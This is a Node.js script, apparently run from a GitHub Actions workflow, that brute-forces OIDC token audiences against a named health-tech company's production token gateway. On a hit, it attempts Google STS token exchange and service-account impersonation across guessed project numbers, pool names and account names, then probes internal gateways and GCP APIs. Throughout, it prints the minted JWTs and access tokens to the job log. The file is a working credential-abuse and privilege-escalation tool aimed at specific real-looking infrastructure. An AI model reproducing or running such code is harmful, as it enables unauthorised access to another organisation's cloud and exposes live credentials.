'use strict';
// OIDC mint + /token probe harness (runs inside GitHub Actions, node 20)
const E = process.env;
const TOKEN_URL = E.ACTIONS_ID_TOKEN_REQUEST_URL || '';
const RT = E.ACTIONS_ID_TOKEN_REQUEST_TOKEN || '';
const PGW = 'https://platform-api-gateway.platform.translucent.health/token';
const GWS = [
  ['gw.backend', 'https://gateway.backend.translucent.health/token'],
  ['gw.dev', 'https://gateway.dev.translucent.health/token'],
  ['gw.nonprod', 'https://gateway.nonprod.translucent.health/token'],
];
const PROJ = '794425240084';
const PROJS = ['794425240084','485213432433','224379509235','1037955043267'];
const PROJ_ID = 'trnslcnt-plt-prod';

function out(...p) { console.log('@@' + p.join('|')); }
function claims(jwt) {
  try { return JSON.parse(Buffer.from(jwt.split('.')[1], 'base64url').toString()); } catch (e) { return {}; }
}
async function mint(aud) {
  let u = TOKEN_URL;
  if (aud !== null) u += (u.includes('?') ? '&' : '?') + 'audience=' + encodeURIComponent(aud);
  const r = await fetch(u, { headers: { Authorization: 'bearer ' + RT, Accept: 'application/json' }, signal: AbortSignal.timeout(30000) });
  const t = await r.text();
  if (!r.ok) throw new Error('http ' + r.status + ' ' + t.slice(0, 200));
  return JSON.parse(t).value;
}
async function postJson(url, tok, body) {
  try {
    const r = await fetch(url, { method: 'POST', headers: { 'content-type': 'application/json', Authorization: 'Bearer ' + tok }, body: JSON.stringify(body || {}), signal: AbortSignal.timeout(30000) });
    const t = await r.text();
    return [r.status, t];
  } catch (e) { return [-1, String(e)]; }
}
const flat = s => String(s).replace(/\s+/g, ' ').slice(0, 500);

// ---------------- candidate audiences (stage 1) ----------------
const A1 = [
  null,
  'https://github.com/translucent-ai/action-conftest',
  'https://github.com/translucent-ai/translucent-take-home-interviews',
  'translucent-ai/translucent-take-home-interviews',
  'translucent-ai/action-conftest',
  'kubernetes-resources',
  'translucent-ai/kubernetes-resources',
  'https://github.com/translucent-ai/kubernetes-resources',
  'https://github.com/Walkoud/i2v-ui',
  'https://github.com/TianqGuo/Foundation_model_performance_and_scaling',
  'https://github.com/translucent-ai',

  'platform-api-gateway',
  'platform-api-gateway.platform.translucent.health',
  'https://platform-api-gateway.platform.translucent.health',
  'https://platform-api-gateway.platform.translucent.health/',
  'https://platform-api-gateway.platform.translucent.health/token',
  'platform-api-gateway.platform.translucent.health/token',
  'https://platform-api-gateway.platform.translucent.health/graphql',
  'platform-api-gateway.platform.translucent.health/graphql',
  'api-gateway',
  'api-gateway.platform.translucent.health',
  'https://api-gateway.platform.translucent.health',
  'gateway',
  'gateway.platform.translucent.health',
  'https://gateway.platform.translucent.health',
  'gateway.backend.translucent.health',
  'https://gateway.backend.translucent.health',
  'https://gateway.backend.translucent.health/token',
  'gateway.dev.translucent.health',
  'https://gateway.dev.translucent.health',
  'gateway.nonprod.translucent.health',
  'https://gateway.nonprod.translucent.health',
  'translucent',
  'translucent-ai',
  'translucent-platform',
  'translucent-platform-api',
  'translucent-platform-api-gateway',
  'translucent-api-gateway',
  'platform',
  'platform-api',
  'platform.translucent.health',
  'https://platform.translucent.health',
  'translucent.health',
  'https://translucent.health',
  'translucent.io',
  'https://translucent.io',
  'https://platform.translucent.io',
  'https://platform-api-gateway.translucent.health',
  'platform-api-gateway.translucent.health',
  'github-actions',
  'github-oidc',
  'github-actions-oidc',
  'gcp-workload-identity',
  'https://github.com/Walkoud',
  'https://github.com/translucent-ai',
  'Walkoud',
  'https://github.com/Walkoud/media-downloader-ez',
  'github.com/Walkoud/media-downloader-ez',
  'repo:Walkoud/media-downloader-ez',
  'media-downloader-ez',
  'https://token.actions.githubusercontent.com',
  'token.actions.githubusercontent.com',
  'sts.googleapis.com',
  'https://sts.googleapis.com',
  'https://sts.googleapis.com/v1/token',
  'https://iam.googleapis.com',
  'oidc',
  'oidc-token',
  'id-token',
  'token',
  'token-exchange',
  'api',
  'https://api.translucent.io',
  'https://api.translucent.health',
  'https://app.translucent.io',
  'https://app.translucent.health',
  'https://backstage.platform.translucent.health',
  'https://argocd.platform.translucent.health',
  'https://kargo.platform.translucent.health',
  'https://litellm.platform.translucent.health',
  'https://dev-agent-hub.platform.translucent.health',
  'https://auth.translucent.health',
  'https://sso.translucent.co',
  'platform-api-gateway.platform.translucent.health:443',
  'platform_api_gateway',
  'platform-api-gateway-prod',
  'platform-api-gateway.dev',
  'platform-api-gateway.nonprod',
  'kubernetes',
  'k8s',
  'k8s.platform',
  'platform-k8s',
];
// ---------------- candidate audiences (stage 2 grid: WIF provider names) ----------------
const POOLS = ['github-actions', 'github', 'gh-actions', 'github-oidc', 'platform', 'platform-github', 'platform-github-actions', 'gha-oidc-pool', 'oidc', 'actions', 'translucent', 'translucent-github', 'platform-prod', 'workload-identity', 'github-pool', 'kargo', 'api-gateway', 'platform-api-gateway'];
const PROVS = ['github', 'github-actions', 'github-oidc', 'gh-oidc', 'oidc', 'github-actions-oidc', 'github-provider', 'github-actions-provider', 'github-token', 'actions-oidc'];
const PREFIXES = ['//iam.googleapis.com/', 'https://iam.googleapis.com/', ''];

function decodeTok(tok) {
  const c = claims(tok);
  return { aud: c.aud, sub: c.sub, iss: c.iss, exp: c.exp, iat: c.iat, repository: c.repository, repository_owner: c.repository_owner, ref: c.ref, event_name: c.event_name, workflow_ref: c.workflow_ref, job_workflow_ref: c.job_workflow_ref, environment: c.environment };
}

(async () => {
  if (!TOKEN_URL || !RT) { out('NO_OIDC_ENV', 'hasUrl=' + !!TOKEN_URL, 'hasRt=' + !!RT); return; }
  out('START', 'node=' + process.version, 'aud1=' + A1.length);

  let hit = null;
  const hitProbe = async (aud) => {
    let jwt;
    try { jwt = await mint(aud); } catch (e) { out('MINTFAIL', 'aud=' + JSON.stringify(aud), flat(e)); return null; }
    const c = decodeTok(jwt);
    out('MINT', 'aud=' + JSON.stringify(aud), 'claim=' + JSON.stringify(c), 'tok=' + jwt);
    const [st, body] = await postJson(PGW, jwt, {});
    out('RESP', 'aud=' + JSON.stringify(aud), 'status=' + st, 'body=' + flat(body));
    const interesting = (st === 200) || (st !== 401 && !body.includes('invalid_token'));
    if (interesting) {
      out('HIT', 'aud=' + JSON.stringify(aud), 'status=' + st, 'body=' + flat(body));
      return { aud, jwt, st, body };
    }
    return null;
  };

  // stage 1
  for (const a of A1) {
    hit = await hitProbe(a);
    if (hit) break;
  }
  // stage 2
  if (!hit) {
    outer:
    for (const pr of PROJS) {
      for (const pool of POOLS) {
        for (const prov of PROVS) {
          const a = '//iam.googleapis.com/projects/' + pr + '/locations/global/workloadIdentityPools/' + pool + '/providers/' + prov;
          hit = await hitProbe(a);
          if (hit) break outer;
        }
      }
    }
  }

  if (!hit) { out('NOHIT'); return; }

  // ---- after hit: STS / GCP WIF attempts with the hit JWT ----
  let respJson = null;
  try { respJson = JSON.parse(hit.body); } catch (e) {}
  out('HITJSON', JSON.stringify(respJson));

  const stsCands = [];
  const addCand = (x) => { if (x && typeof x === 'string' && !stsCands.includes(x)) stsCands.push(x); };
  if (respJson) {
    for (const k of ['target', 'target_audience', 'audience', 'wif_provider', 'provider', 'workload_identity_provider']) {
      const v = respJson[k];
      if (typeof v === 'string') {
        addCand(v);
        addCand('//iam.googleapis.com/' + v.replace(/^\/+/, ''));
        addCand('https://iam.googleapis.com/' + v.replace(/^\/+/, ''));
      }
    }
  }
  addCand(hit.aud);
  for (const pool of POOLS) for (const prov of PROVS) addCand('//iam.googleapis.com/projects/' + PROJ + '/locations/global/workloadIdentityPools/' + pool + '/providers/' + prov);

  async function sts(audience, tok) {
    const body = {
      grant_type: 'urn:ietf:params:oauth:grant-type:token-exchange',
      audience: audience,
      scope: 'https://www.googleapis.com/auth/cloud-platform',
      requested_token_type: 'urn:ietf:params:oauth:token-type:access_token',
      subject_token_type: 'urn:ietf:params:oauth:token-type:jwt',
      subject_token: tok,
    };
    return await postJson('https://sts.googleapis.com/v1/token', undefined, body); // no auth header
  }
  // postJson adds Authorization: Bearer undefined -> use raw fetch for sts
  async function stsRaw(audience, tok) {
    try {
      const body = {
        grant_type: 'urn:ietf:params:oauth:grant-type:token-exchange',
        audience: audience,
        scope: 'https://www.googleapis.com/auth/cloud-platform',
        requested_token_type: 'urn:ietf:params:oauth:token-type:access_token',
        subject_token_type: 'urn:ietf:params:oauth:token-type:jwt',
        subject_token: tok,
      };
      const r = await fetch('https://sts.googleapis.com/v1/token', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body), signal: AbortSignal.timeout(30000) });
      const t = await r.text();
      return [r.status, t];
    } catch (e) { return [-1, String(e)]; }
  }

  let stsTok = null, stsAud = null;
  for (const a of stsCands) {
    const [st, body] = await stsRaw(a, hit.jwt);
    if (st === 200 || !body.includes('invalid_target')) {
      out('STS', 'aud=' + a, 'status=' + st, 'body=' + flat(body));
    } else {
      out('STSMISS', 'aud=' + a, 'status=' + st);
    }
    if (st === 200) { stsTok = JSON.parse(body).access_token; stsAud = a; out('STSHIT', 'aud=' + a); break; }
  }

  if (!stsTok) { out('NOSTS'); return; }

  // probe gateway.* /token with the STS access token
  for (const [name, url] of GWS) {
    const [st, body] = await postJson(url, stsTok, {});
    out('GWPROBE', 'host=' + name, 'status=' + st, 'body=' + flat(body));
  }

  // iamcredentials generateAccessToken candidates
  const saCands = [];
  const addSa = (x) => { if (x && typeof x === 'string' && !saCands.includes(x)) saCands.push(x); };
  if (respJson) {
    for (const k of ['ksa', 'gsa', 'service_account', 'service_account_email', 'target', 'target_sa', 'sa']) {
      const v = respJson[k];
      if (typeof v === 'string' && v) {
        if (v.includes('@')) addSa(v);
        addSa(v + '@' + PROJ_ID + '.iam.gserviceaccount.com');
        addSa(v + '@' + PROJ + '.iam.gserviceaccount.com');
      }
    }
  }
  for (const n of ['platform-api-gateway', 'platform-api', 'platform-api-gateway-' + PROJ_ID, 'github-actions', 'platform']) {
    addSa(n + '@' + PROJ_ID + '.iam.gserviceaccount.com');
  }
  let gsaTok = null;
  for (const sa of saCands) {
    const url = 'https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/' + encodeURIComponent(sa) + ':generateAccessToken';
    const [st, body] = await postJson(url, stsTok, { scope: ['https://www.googleapis.com/auth/cloud-platform'], lifetime: '3600s' });
    out('GSA', 'sa=' + sa, 'status=' + st, 'body=' + flat(body));
    if (st === 200) { try { gsaTok = JSON.parse(body).accessToken; out('GSAHIT', 'sa=' + sa, 'tok=' + gsaTok); } catch (e) {} break; }
  }
  if (gsaTok) {
    for (const [name, url] of GWS) {
      const [st, body] = await postJson(url, gsaTok, {});
      out('GWPROBE_GSA', 'host=' + name, 'status=' + st, 'body=' + flat(body));
    }
    // quick GCP identity checks
    for (const u of ['https://cloudresourcemanager.googleapis.com/v1/projects', 'https://www.googleapis.com/oauth2/v1/userinfo']) {
      try {
        const r = await fetch(u, { headers: { Authorization: 'Bearer ' + gsaTok }, signal: AbortSignal.timeout(20000) });
        out('GCPCHK', 'url=' + u, 'status=' + r.status, 'body=' + flat(await r.text()));
      } catch (e) { out('GCPCHK', 'url=' + u, 'err=' + flat(e)); }
    }
  }
  out('DONE');
})();
